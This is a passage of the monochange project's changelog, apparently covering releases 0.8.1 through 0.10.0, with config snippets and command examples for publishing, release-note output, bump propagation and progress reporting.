monochange run release --dry-run --quiet
```

Configured workflows that intentionally set their own `format` default keep that explicit choice.

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #662](https://github.com/monochange/monochange/pull/662) · _Related issues:_ [#661](https://github.com/monochange/monochange/issues/661)

#### Make package publishing outcomes obvious

Package publishing now starts human-readable output with a distinct outcome such as `Published 3 packages`, `Would publish 3 packages`, `No packages need publishing`, or `Publishing failed for 1 package`. Published or planned package versions appear immediately below the headline, with explicit counts for versions that already exist, are blocked, failed, or were not attempted.

Pass `--show-all` to `PublishPackages` or `PlaceholderPublish` when you need every package's status, trusted-publishing metadata, command, stdout, and stderr. JSON and template output always retain all package rows.

`PackagePublishSummary` now reports each domain status directly. Replace `expected`, `succeeded`, and `skipped` with `total()`, `published`, `already_exists`, `blocked`, and `not_attempted` as appropriate:

```rust
let summary = report.summary();
assert_eq!(summary.total(), report.packages.len());
assert_eq!(summary.published, 3);
assert_eq!(summary.already_exists, 2);
```

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #663](https://github.com/monochange/monochange/pull/663)

#### Raise the default publish timeout from 60 to 300 seconds

`cargo publish` waits for crates.io's server-side verification to complete, and that can take minutes when the registry queue is backed up. During the monosecret v0.3.3 release, `cargo publish --locked -p monosecret` needed ~4 minutes and exhausted all three 60-second attempts, failing the release's publish step (and skipping `monosecret_derive`, which depends on the crate being present first).

The default `publish.timeout.timeout_seconds` is now `300` seconds. The timeout is a ceiling, not a delay: publishes that finish quickly are unaffected, while slow registries no longer report spurious failures (or leave a package unpublished after a run that actually succeeded server-side).

The schema default is part of the published contract, so the release-record and configuration schemas advance to `v0.6`; the `0.5` → `0.6` migration edge accepts existing records unchanged. Override the default per ecosystem or per package, and set `timeout_seconds = 0` to disable the timeout entirely:

```toml
[ecosystems.cargo.publish.timeout]
timeout_seconds = 300
retries = 2
```

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #671](https://github.com/monochange/monochange/pull/671) · _Related issues:_ [#630](https://github.com/monochange/monochange/issues/630)

#### Explain command progress and failures without debug logging

monochange now uses one progress reporter for workspace loading, validation, linting, publishing, workflow steps, and subprocess output. Interactive terminals can animate, while CI and captured output receive the same events as complete lines without terminal control sequences.

Failures now include a stable diagnostic code, relevant command or file context, and a suggested next action when one is available. Failed checks keep their full result on stdout, so automation can inspect it without searching through stderr.

Use `--progress-format json` for a newline-delimited machine event stream. `--log-level debug` remains available for maintainer tracing and now disables animation so trace records stay readable.

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #667](https://github.com/monochange/monochange/pull/667)

## [0.10.0](https://github.com/monochange/monochange/releases/tag/v0.10.0) (2026-09-03)

### 💥 Breaking Change

#### preserve release-note output identity in prepared releases

> **Breaking change:** `PreparedChangelog` adds public `output` and `stream` fields. Callers that construct it directly must initialize both fields. Existing serialized prepared releases remain readable because missing identities deserialize as `default`.

Prepared releases and release records now retain the named destination and audience stream for every changelog artifact. That identity lets later commit and hosted-release steps select the intended notes deterministically instead of guessing from a path or taking the first changelog for a target.

**Before:**

```rust
let changelog = PreparedChangelog {
    owner_id,
    owner_kind,
    path,
    format,
    notes,
    rendered,
};
```

**After:**

```rust
let changelog = PreparedChangelog {
    owner_id,
    owner_kind,
    output: "default".to_owned(),
    stream: "default".to_owned(),
    path,
    format,
    notes,
    rendered,
};
```

Use `default` for both new fields when migrating callers that want the existing single-changelog behavior. Release records written before this change are normalized to the same identities when they are loaded.

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #652](https://github.com/monochange/monochange/pull/652)

### 🚀 Feature

#### add `--format json-min` and guarantee plain text JSON output

Every command that accepts `--format json` (and every cli step `format` input) now guarantees plain-text JSON: no text colors, no background colors, and no other terminal styling leak into the output, even when color support would otherwise be detected. Machine consumers can pipe the output to a JSON parser without stripping escape sequences.

A new `json-min` choice renders the exact same data minified, with no indentation and no whitespace between tokens, which is convenient for piping into `--jq` filters, CI annotations, or log systems that prefer compact payloads.

```bash
# before
monochange run release --dry-run --format json
# → pretty-printed JSON (multi-line, indented)

# after — same data, one compact line
monochange run release --dry-run --format json-min
```

```bash
monochange versions list --format json-min
# {"core":"0.1.0"}
```

`json-min` is accepted anywhere `json` was: `analyze`, `check`, `lint`, `migrate`, `subagents`, `versions list/sync`, and the built-in step inputs (`[cli.*]` command inputs with `type = "choice"`, `choices = ["text", "json", "md"]` now also accept `"json-min"`):

```toml
[cli.release]
inputs = [
	{ name = "format", type = "choice", choices = ["text", "json", "json-min", "markdown"], default = "markdown" },
]
```

Rejecting a JSON format no longer depends on terminal color detection either: styling is applied exclusively in `text` and `markdown` modes, so `NO_COLOR`-style env vars are no longer needed to keep JSON output clean in CI.

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #648](https://github.com/monochange/monochange/pull/648) · _Related issues:_ [#2048](https://github.com/monochange/monochange/issues/2048), [#646](https://github.com/monochange/monochange/issues/646), [#652](https://github.com/monochange/monochange/issues/652), [#654](https://github.com/monochange/monochange/issues/654)

#### add `publish.fail_on_duplicate` and keep already-published packages skipped by default

`monochange step publish-packages` now documents its default behavior explicitly: when a version is already published on the target registry, the package is skipped (`skipped_existing`) instead of failing the step. Only packages that genuinely cannot publish fail the step, so re-running a partially published release stays green.

A new per-package (and per-ecosystem) publish option opts into the strict behavior:

```toml
[package.pina_sdk_ids.publish]
fail_on_duplicate = true
```

With `fail_on_duplicate` enabled, a package whose version already exists on the registry (release mode only, including dry runs) is reported as `failed` with the message `… already exists on … and`publish.fail_on_duplicate`rejects duplicate version publications`, remaining packages are marked as not attempted, and the step exits non-zero. Placeholder publishing keeps its idempotent skip behavior regardless of the setting. The option flows from `monochange.toml` into release-record publication targets and the built-in `PublishPackages` step, and is documented in the configuration guide and the regenerated JSON Schemas.

The built-in `publish-packages` step also exposes the policy as a boolean CLI input: `monochange step publish-packages --fail-on-duplicate` forces the strict policy for that run and overrides per-package settings without editing configuration. Dry-run integration tests snapshot the skip, failure, and planned outcomes for both the configuration-driven and CLI-driven variants.

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #645](https://github.com/monochange/monochange/pull/645) · _Related issues:_ [#2048](https://github.com/monochange/monochange/issues/2048), [#646](https://github.com/monochange/monochange/issues/646), [#652](https://github.com/monochange/monochange/issues/652), [#654](https://github.com/monochange/monochange/issues/654)

#### extract one configured release-note output without preparing a release

The new read-only `monochange notes` command renders the stream and format selected by a named changelog output. It prints one artifact to stdout by default, accepts `--target` when an output covers multiple packages or groups, and writes only an explicitly requested `--file` path.

**Before:** automation had to parse the complete dry-run manifest or prepare configured changelog files to obtain one audience's notes.

```bash
monochange step prepare-release --dry-run --format json
```

**After:** select the configured artifact directly.

```bash
monochange notes --output user --target app
monochange notes --output user --target app --file artifacts/app-release-notes.md
```

Rendering does not update manifests, consume changesets, or write the configured changelog destination. The bundled agent skill documents how to choose stream-specific types, author separate developer and user changesets, validate them, and use extracted notes in reviews, CI, hosted releases, app-store releases, or patch delivery.

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #652](https://github.com/monochange/monochange/pull/652)

### 🐛 Fixed

#### ignore deleted release records when discovering the release commit

Release-record discovery listed release-record paths through `git diff-tree` without excluding deletions, so a commit that _removed_ a release record — for example when reverting a release preparation — made `monochange step publish-packages`, `tag-release`, and `release-record` fail with:

```
discovery error: failed to read `.monochange/releases/<hash>/release.json` at commit `<sha>`: fatal: path … does not exist in '<sha>'
```

Discovery now excludes deleted paths (`--diff-filter=d`), so reverting a release preparation walks past the deleting commit to the release commit that actually added the record.

```bash
# before — failed on any commit that deleted a release record
monochange step publish-packages --dry-run
# discovery error: failed to read .monochange/releases/…/release.json at commit …

# after — deleted records are skipped and discovery walks to the record commit
monochange step publish-packages --dry-run
```

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #655](https://github.com/monochange/monochange/pull/655) · _Related issues:_ [#2048](https://github.com/monochange/monochange/issues/2048), [#646](https://github.com/monochange/monochange/issues/646), [#652](https://github.com/monochange/monochange/issues/652), [#654](https://github.com/monochange/monochange/issues/654)

#### enforce configured type-scoped changeset policies

Custom changelog types can now enforce their configured changeset body policy during `monochange check`. This makes release-note contracts such as separate user impact, developer notes, and rollout sections auditable before a release is planned.

For example, repositories can map an app-specific type into a custom release-note section and validate its content:

```toml
[changelog.sections]
app_features = { heading = "App features", priority = 10 }

[changelog.types]
app_feature = { bump = "minor", section = "app_features" }

[lints.rules]
"changesets/types/app_feature" = {
  level = "error",
  required_bump = "minor",
  required_sections = ["User impact", "Developer notes"],
}
```

Previously, Monochange accepted and validated the `changesets/types/app_feature` configuration but did not register a matching lint runner. A changeset missing `Developer notes` therefore passed `monochange check`. The changeset lint suite now receives the configured type names and creates a scoped runner for each one, so the same changeset fails with the configured dynamic rule id and a concrete missing-section error.

The static lint catalog and existing `changesets/bump/<severity>` policies are unchanged.

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #650](https://github.com/monochange/monochange/pull/650) · _Related issues:_ [#2048](https://github.com/monochange/monochange/issues/2048), [#646](https://github.com/monochange/monochange/issues/646), [#652](https://github.com/monochange/monochange/issues/652), [#654](https://github.com/monochange/monochange/issues/654)

#### publish all configured packages regardless of workspace layout

`monochange step publish-packages`, `monochange step placeholder-publish`, `monochange step publish-readiness`, and `monochange step plan-publish-rate-limits` no longer depend on the generic workspace walk when they resolve the packages selected by a release record. They now use the same configured-package discovery that release planning uses, so a package whose `monochange.toml` entry enables publishing is always captured — even when it lives in a separate Cargo/npm/Dart workspace that the repository-wide walk cannot see (for example a separate workspace under a gitignored directory, a nested git worktree, or an ignored directory name such as `target/` or `book/`).

Previously, a release record could list two packages while the publish run silently published only the one inside the primary workspace tree. The other package disappeared from the publish report, readiness output, and rate-limit batches without any warning. Publishing now follows the configuration: if the configuration says a package will be published, it is published.

Command:

```bash
monochange step publish-packages --dry-run --format json
```

**Before (output):** `beta` is configured with `publish = { enabled = true }` and listed in the release record, but lives in a separate workspace outside the discovery tree.

```json
{
	"package_publish": {
		"packages": [{ "package": "alpha", "status": "planned" }],
		"summary": { "expected": 1 }
	}
}
```

**After (output):**

```json
{
	"package_publish": {
		"packages": [
			{ "package": "alpha", "status": "planned" },
			{ "package": "beta", "status": "planned" }
		],
		"summary": { "expected": 2 }
	}
}
```

Configured packages that can no longer be discovered on disk now fail the run with a clear discovery error instead of being dropped silently.

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #649](https://github.com/monochange/monochange/pull/649) · _Related issues:_ [#2048](https://github.com/monochange/monochange/issues/2048), [#646](https://github.com/monochange/monochange/issues/646), [#652](https://github.com/monochange/monochange/issues/652), [#654](https://github.com/monochange/monochange/issues/654)

#### polish the monochange readme layout and shorten headings

The monochange readme now centers its title, logo, badges, and intro blockquote at the top of the page, uses `<br />` spacing before headings and after every section for more breathing room between sections, and shortens every section heading to one or two Title Case words.

The workspace crate catalog is now a table with one row per crate: the crate name, its crates.io and docs.rs badge links, and a short description, replacing the nested bullet list.

```markdown
# before

## Command and automation matrix

- `monochange`: end-user CLI and orchestration layer for discovery, planning, and CLI-defined release commands.
  - [![Crates.io](…)](…) [![Docs.rs](…)](…)

# after

## Commands

| Crate        | Badges                                  | Description                                                                                     |
| ------------ | --------------------------------------- | ----------------------------------------------------------------------------------------------- |
| `monochange` | [![Crates.io](…)](…) [![Docs.rs](…)](…) | end-user CLI and orchestration layer for discovery, planning, and CLI-defined release commands. |
```

The `Repository development` section is renamed to `Contributing`, and shared documentation blocks were renamed with it (`Quick CLI workflow` becomes `Quick Start`, which also shortens the `monochange --help` long help heading). The regenerated npm `@monochange/cli` README and `@monochange/skill` docs inherit the same table and heading updates through the shared `mdt` blocks.

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #651](https://github.com/monochange/monochange/pull/651)

#### skip cross-repository issue references and tolerate missing issues in release comments

`monochange step comment-released-issues` used to fail the whole release automation when a released changeset referenced an issue in another repository (GitHub `owner/repo#123` shorthand). The issue-reference extractor recognized the `owner/repo` prefix but discarded it, so a link such as `[actions/toolkit#2048](https://github.com/actions/toolkit/issues/2048)` was resolved as a monochange issue and the GitHub API returned 404 — which failed the `release-post-merge` workflow after the release had already published.

Issue references are now scoped to the configured repository: only bare `#123` references and `owner/repo#123` references whose prefix matches the configured repository are attributed to the release; references for other repositories are ignored.

```bash
# before — failed the release post-merge workflow with
# config error: GitHub API GET /repos/monochange/monochange/issues/2048/comments failed: status 404
monochange step comment-released-issues --from-ref HEAD --auto-close-issues

# after — cross-repository references are skipped and missing issues no longer fail the step
monochange step comment-released-issues --from-ref HEAD --auto-close-issues
```

When a referenced issue cannot be resolved (deleted or made private after the release record was written), the step now reports it as `skipped_missing` in the step outcome instead of failing, so one stale reference can no longer block a release from being announced.

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #653](https://github.com/monochange/monochange/pull/653) · _Related issues:_ [#123](https://github.com/monochange/monochange/issues/123), [#2048](https://github.com/monochange/monochange/issues/2048)

## [0.9.2](https://github.com/monochange/monochange/releases/tag/v0.9.2) (2026-08-29)

### 🚀 Feature

#### condense redundant changeset entries with `changesets/prefer-inline`

Change entries written as objects can now be flagged and automatically rewritten when they only repeat what the inline form already implies. `monochange check` reports a `changesets/prefer-inline` error for entries such as `bump` plus `type` where the type already implies the same bump, for objects that only declare `type`, and for bare `bump` entries whose bump keyword is also a change type that implies the same bump. `monochange check --fix` collapses them to the concise inline entry. The rule is on by default for every project and is part of the `changesets/recommended` preset.

**Before:**

```markdown
---
"@monochange/cli":
  bump: minor
  type: feat
---
```

**After (`monochange check --fix`):**

```markdown
---
"@monochange/cli": feat
---
```

A bare bump entry is converted too when the bump keyword is also a change type that implies the same bump: `"@monochange/cli": { bump: minor }` becomes `"@monochange/cli": minor`, keeping the bump and gaining the type.

Entries that would change meaning inline are left untouched: explicit `version` values, `caused_by` references, bumps that disagree with the type default, and bare `bump` keywords that are not configured change types.

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #640](https://github.com/monochange/monochange/pull/640)

#### declare how packages and groups propagate bumps to dependents

Release planning now supports per-package and per-group `bump_propagation` in `monochange.toml`. A package or group can declare that its changes are matched by dependents (`inherit`), bounded by a maximum (`bump_propagation_max`), pinned to a fixed floor (`none`/`patch`/`minor`/`major`), or left at the workspace `[defaults].parent_bump`. `monochange check` and release planning honor these declarations, and the JSON schema and the monochange skill documentation describe the new fields.

**Before (only the workspace-wide floor existed; a breaking dependency left dependents at `parent_bump`):**

```toml
[defaults]
parent_bump = "patch"
```

```markdown
---
sdk-core: breaking
---
```

Plan: `sdk-core` → major, but every dependent (app, cli) only → patch, even though a breaking dependency is itself breaking for them.

**After (declare inheritance with a clamp, and a floor on another package):**

```toml
[package."@solana/kit"]
path = "crates/kit"
bump_propagation = "inherit"
bump_propagation_max = "minor"

[package."@solana/leaf"]
path = "crates/leaf"
bump_propagation = "none"
```

```markdown
---
kit: breaking
---
```

Release plan: `kit` → major, `app` → minor (inherit matches breaking, clamped to minor), and nothing releases for the leaf's dependent. Groups can declare their own propagation, which overrides declarations of member packages, and changesets can still author an explicit bump for a dependent with `caused_by`.

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #643](https://github.com/monochange/monochange/pull/643)

#### add `[defaults].bump_propagation` and most-specific-first precedence

Bump propagation policies now resolve most-specific-first: a package declaration overrides its group declaration, which overrides the new `[defaults].bump_propagation` (with the optional `[defaults].bump_propagation_max` clamp), which overrides the legacy `[defaults].parent_bump` floor.

**Before (only the workspace floor applied to undeclared targets):**

```toml
[defaults]
parent_bump = "major"
```

Every dependent of any changed package had to release major, even when the source's change was a patch.

**After (workspace-wide inherit fallback without redeclaring per package):**

```toml
[defaults]
bump_propagation = "inherit"

[group.kit]
packages = ["kit-core"]

[package.kit-core]
bump_propagation = "inherit"
bump_propagation_max = "minor"
```

Precedence: the most specific declaration wins — the kit-core package clamp (minor) overrides the group's unclamped inherit, which overrides the defaults. Packages and groups with no declaration pick up the defaults inherit; a target can still pin itself with `bump_propagation = "none"`.

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #644](https://github.com/monochange/monochange/pull/644) · _Related issues:_ [#643](https://github.com/monochange/monochange/issues/643)

<details>
<summary><strong>📖 Documentation</strong></summary>

#### refresh documentation and remove stale CLI references

Updated the guide, reference, crate readme, and agent-facing documentation to match the current CLI model:

- configured `[cli.*]` workflows are documented as `monochange run <name>` commands
- the removed `mc` binary alias is no longer referenced as an install option
- stale `monochange <command>` invocations were replaced with the nested `step` or `run` paths
- generated subagent instructions no longer list the `monochange` executable twice
- knope migration guide now shows the built-in regex versioned-file support instead of a manual `sed` fallback
- duplicated `monochange --help` lines and a duplicated registry entry were removed
- prose was tightened and em dashes were replaced with colons or sentence breaks

The monochange skill now prefers the inline changeset type shorthand whenever the intended bump matches the type's default bump, and reserves object syntax for overriding a type's default bump.

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #637](https://github.com/monochange/monochange/pull/637) · _Related issues:_ [#637](https://github.com/monochange/monochange/issues/637)

#### add the monochange logo across readme, docs.rs, and the mdBook

Every published crate now renders the monochange mark on docs.rs through `html_logo_url`, and docs.rs pages use the matching favicon through `html_favicon_url`. The mark itself is a chunky lowercase `mc` monogram with a version-bump arrow in the negative space.

- the readme gains a top-level hero logo that follows the reader's theme: a light variant on light GitHub themes and a light-on-dark variant on dark themes, using the `picture` element with `prefers-color-scheme`
- the mdBook in `docs/` picks up a new `favicon.png`
- `assets/` holds the exported logo sizes (280, 512, 1024), the dark variant, and a multi-size `favicon.ico`
- a reserve mark (the navy Converge badge) is kept under `assets/reserve/` for a future rebrand

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #641](https://github.com/monochange/monochange/pull/641)

</details>

## [0.9.1](https://github.com/monochange/monochange/releases/tag/v0.9.1) (2026-08-19)

### 🐛 Fixed

#### Cap the group option label length in the interactive change picker

Groups can contain dozens of packages, and the picker previously inlined every package id into the option label. A label longer than the terminal width wraps onto multiple rows, which corrupts the picker's single-row-per-option layout: option scrolling and filter input echo stop working. Labels now inline the package ids only while the result stays short and fall back to `[group] <id> (<count> packages)` otherwise.

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #636](https://github.com/monochange/monochange/pull/636)

#### Add `-i` short flag and hide the loader during interactive prompts

`monochange create` (and every schema-built step command) now accepts `-i` as a short flag for `--interactive`, matching the documented example.

The progress spinner is now paused while the interactive change wizard owns the terminal, so the loader no longer animates over the selector UI. It restarts while the change file is written, so the loader only shows while work is actually being done.

Custom commands can now run interactive tools in `Command` steps by passing an `interactive` input:

```toml
[cli.wizard]
inputs = [
	{ name = "interactive", type = "boolean", default = false, short = "i" },
]
steps = [
	{ name = "run wizard", type = "Command", command = "my-tui", inputs = ["interactive"] },
]
```

Interactive `Command` steps run with inherited stdio so the tool can read from stdin and render its own UI, and the spinner is suppressed for the step. Output is not captured for interactive steps.

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #636](https://github.com/monochange/monochange/pull/636)

#### Add `--release-json` opt-in for writing release records during preview

`monochange preview` (and any dry-run `PrepareRelease`) no longer writes the release record (`.monochange/releases/<hash>/release.json`) by default. Pass `--release-json` to opt back into writing it during a dry run.

```bash
# preview without touching the release record
monochange preview

# preview that also writes release.json
monochange preview --release-json
```

Dry-run output now notes when the release record was skipped so the opt-in is discoverable. The git-ignored local manifest cache (`.monochange/local/release-manifest.json`) is still written in dry runs for downstream step rendering.

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #633](https://github.com/monochange/monochange/pull/633)

#### Keep publish progress lines on their own lines next to the step spinner

Publish progress events (for example `◆ Publishing 56 packages …` and per-package `⏭️`/`✅`/`❌` lines) previously appended to the active CLI step spinner line, so leading symbols appeared mid-line instead of at the start of a new line.

Both reporters now share the global stderr lock, and publish progress clears the active spinner line before writing, so every publish progress line starts on its own line while the step spinner continues animating below it.

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #631](https://github.com/monochange/monochange/pull/631)

#### Swap the load status indicator frames in place instead of reprinting the line

The load status indicator (spinner) previously rewrote its full line on every 90ms frame tick. When output is captured through a pty or log capture tool that renders carriage returns as new lines, every frame change produced a separate line, making logs very long.

The spinner now writes the full line only when the content changes — when it starts or after another writer (for example command output or publish progress) clears the line. Between those events it swaps only the frame character in place, so captured output stays compact while terminals still animate.

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #635](https://github.com/monochange/monochange/pull/635)

#### Skip the second workspace configuration load during `step prepare-release`

`step prepare-release` (and the `DisplayVersions` step) previously loaded the full workspace configuration twice: once for CLI command dispatch and again inside release planning. In repositories with many packages or broad `versioned_files` globs, each load re-expands workspace globs and re-validates package definitions, so the redundant load doubled the startup cost.

Release planning now accepts the already-loaded configuration, so the CLI passes it through instead of reloading. The public `prepare_release` API keeps loading the configuration itself, and phase timing output is unchanged.

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #634](https://github.com/monochange/monochange/pull/634) · _Related issues:_ [#568](https://github.com/monochange/monochange/issues/568), [#620](https://github.com/monochange/monochange/issues/620)

## [0.9.0](https://github.com/monochange/monochange/releases/tag/v0.9.0) (2026-08-14)

### 💥 Breaking Change

#### Remove colon-delimited built-in step compatibility

> **Breaking change** — colon-delimited top-level built-in step tokens are no longer accepted.
>
> Split each obsolete generated-step token into two arguments: the `step` namespace followed by the step name.

monochange now recognizes built-in steps only through the nested `step <name>` command tree. Obsolete colon-delimited names are no longer parsed, classified, reserved by configuration validation, or suggested by publishing errors, so scripts, telemetry, help text, and configuration all agree on one command shape.

Use the nested invocation:

```nu
monochange step validate
```

Update automation and argument arrays at the same boundary. For example, replace a single generated-step argument with two arguments: `["step", "validate"]`.

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #625](https://github.com/monochange/monochange/pull/625)

### 🐛 Fixed

#### Show workflow progress and preserve command failure output

Configured workflows now report command and step starts on stderr by default, including captured editor and CI runs. Quiet mode and `MONOCHANGE_NO_PROGRESS` still suppress progress. Failed workflows now emit exactly one failed terminal event, run `always_run` cleanup steps, identify later steps skipped after the failure, and never report the failed step or command as successful.

Command:

```bash
monochange run release
```

**Before (stderr):**

```text
# no status while a captured command was running
error: command `build-project` failed: exit status 1
```

**After (stderr):**

```text
monochange running `release`
▶ [1/2] build project (Command)
▶ [1/2] build project (Command) — running command `build-project`
✖ [1/2] build project (Command)
  └─ discovery error: command `build-project` failed: exit status: 1
  │ stdout:
  │ compiler diagnostic
✖ `release` failed
```

Configured command and lockfile command failures preserve the exit status and useful stdout as well as stderr, so users no longer need to rerun the child command to discover stdout-only diagnostics. Package-publish progress also respects quiet mode.

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #629](https://github.com/monochange/monochange/pull/629)

#### Add a configurable publish timeout with retries and a Dart protected-publishing warning

- New `publish.timeout` settings (`timeout_seconds` default 60, `retries` default 2) cap how long a single package publish command may hang before it is killed and retried. Set `timeout_seconds = 0` to disable the timeout.
- Publish commands that time out are retried up to `retries` times; after the final attempt the package is reported as timed out instead of hanging the whole job.
- Dart/pub.dev packages using protected (trusted) publishing from a GitHub Actions `workflow_dispatch` event without a `PUB_TOKEN` fallback now emit a warning explaining that pub.dev automated publishing may require publishing from a pushed tag rather than a workflow dispatch

Configure the timeout per package or ecosystem:

```toml
[package.my-dart-package.publish.timeout]
timeout_seconds = 90
retries = 3
```

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #630](https://github.com/monochange/monochange/pull/630)

#### Sync dependency constraints during release preparation

`PrepareRelease` now automatically refreshes internal workspace dependency constraints after it bumps package versions. For example, a Dart package depending on a sibling that was released from `1.0.0` to `1.1.0` is updated from `sibling: ^1.0.0` to `sibling: ^1.1.0` during release preparation instead of requiring a separate `monochange versions sync` command.

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #607](https://github.com/monochange/monochange/pull/607) · _Closed issues:_ [#606](https://github.com/monochange/monochange/issues/606)

#### Remove the `mc` npm bin alias

> **Breaking change** — the `@monochange/cli` package no longer installs an `mc` executable.
>
> Invoke `monochange` directly, or add your own shell alias if you want the short name locally.

The Rust binary already shipped only `monochange`; this removes the leftover npm `mc` bin entry so the published package and the migration guide agree.

```nu
# before
mc check
mc versions --format json

# after
monochange check
monochange versions --format json
```

Add a local alias if you still want the short name:

```nu
alias mc = monochange
```

Update any scripts, CI workflows, or docs that call `mc` to use `monochange` instead.

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #628](https://github.com/monochange/monochange/pull/628)

## [0.8.4](https://github.com/monochange/monochange/releases/tag/v0.8.4) (2026-07-11)

### 🐛 Fixed

#### exit successfully after fixing all check issues

`monochange check --fix` now re-checks manifests after applying fixes and exits successfully when no errors remain. Changeset heading length diagnostics now refer to the changeset header when the first body line is a heading.

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #621](https://github.com/monochange/monochange/pull/621)

## [0.8.3](https://github.com/monochange/monochange/releases/tag/v0.8.3) (2026-06-29)

### 🐛 Fixed

#### speed up versioned-file glob expansion

Versioned-file and workspace-member glob expansion now goes through one shared workspace-aware glob helper. Broad globs such as `**/pubspec.yaml` skip ignored local tooling, dependency, and vendor trees including `.fvm`, `.repos`, `node_modules`, and `target`, while explicit literal paths can still target ignored directories when that is intentional.

This prevents release planning from scanning and rewriting unrelated checked-out toolchains or nested repositories, and adds regression coverage plus a benchmark for the ignored-tree case.

##### batch glob expansion

Release planning now prewarms a versioned-file path cache and expands all configured globs in a single workspace walk using `workspace_glob_files_many`. Configs with many broad patterns (e.g. 20 `**/metadata-*.json` rules) no longer pay one walk per pattern — the batch API collapses N walks into one shared traversal, matching each candidate path against all compiled patterns in a single pass.

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #620](https://github.com/monochange/monochange/pull/620)

#### clarify placeholder publish package selection coverage

`monochange step placeholder-publish` continues to publish placeholders for every eligible publish-enabled package when no package filter is provided:

```bash
monochange step placeholder-publish
```

Passing `--package` narrows the placeholder publishing plan to the selected package ids only:

```bash
monochange step placeholder-publish --package core
```

This release strengthens the regression coverage for that behavior so automation can rely on the default all-packages mode while still using `--package` for targeted placeholder publishes.

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #617](https://github.com/monochange/monochange/pull/617)

## [0.8.2](https://github.com/monochange/monochange/releases/tag/v0.8.2) (2026-06-18)

### 🐛 Fixed

#### Move rate-limit policy planning into publish core

Keep `monochange` as the CLI crate while moving publish rate-limit policy and window planning helpers into `monochange_publish`.

Ecosystem manifest update planning now lives in the relevant ecosystem crates with `monochange` acting as the CLI orchestrator. Hosted-source adapters now own release URL and release request planning behavior. The test helper crate also centralizes binary lookup for integration tests that need the `monochange` executable. `monochange_github` constrains the GitHub client transitive dependency set so release-job lockfile regeneration stays compatible with the pinned nightly toolchain.

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #614](https://github.com/monochange/monochange/pull/614)

#### include CLI help markdown in published crate packages

The `monochange` crate package now includes markdown files from `src/` when Cargo builds the publish tarball. This keeps embedded CLI help text available to downstream builds and to `cargo publish` verification.

Before this fix, publishing could package `src/cli.rs` without the `src/cli_after_long_help.md` file referenced by `include_str!`, causing the crate verification step to fail with a missing-file error.

Command:

```bash
cargo publish --dry-run --manifest-path crates/monochange/Cargo.toml
```

After this change, the dry run can compile the packaged tarball because `src/cli_after_long_help.md` is included alongside the Rust sources.

The `monochange step publish-packages --stream-output` flag now streams package-manager stdout and stderr while commands run, while still capturing those streams in the publish report. The publish workflow enables this opt-in flag so Cargo verification errors from `cargo publish`, including missing packaged files, are visible in the normal CI log instead of only appearing in a later summarized report or annotation.

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #615](https://github.com/monochange/monochange/pull/615)

## [0.8.1](https://github.com/monochange/monochange/releases/tag/v0.8.1) (2026-06-09)

### 🐛 Fixed

#### Render CLI help from clap definitions

Refactor the CLI help flow so clap is the source of truth for command descriptions, detailed help, and dynamically configured `run` commands. Help snapshots now cover each visible command level separately, preserve ANSI styling, and avoid drifting from the actual clap-rendered output.

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #605](https://github.com/monochange/monochange/pull/605)

#### Promote common workflow steps to top-level CLI commands

Add top-level aliases for commonly used built-in workflow steps, including `create`, `discover`, `config`, `preview`, `prepare`, `affected`, and `diagnose`. The new `preview` command runs the prepare-release workflow in dry-run mode so users can inspect planned release artifacts without writing files.

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #610](https://github.com/monochange/monochange/pull/610)

#### Add custom `version_format` tag templates for package and group release identities

`primary` and `namespaced` continue to work as presets, while custom formats such as `{{ ecosystem }}/{{ name }}/v{{ version }}` can use `{{ name }}`, `{{ version }}`, and `{{ ecosystem }}`. Custom formats must include `{{ version }}`, render valid Git tag names, and avoid collisions with other release owners.

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #613](https://github.com/monochange/monochange/pull/613)

#### Honor default versioned files during release preparation

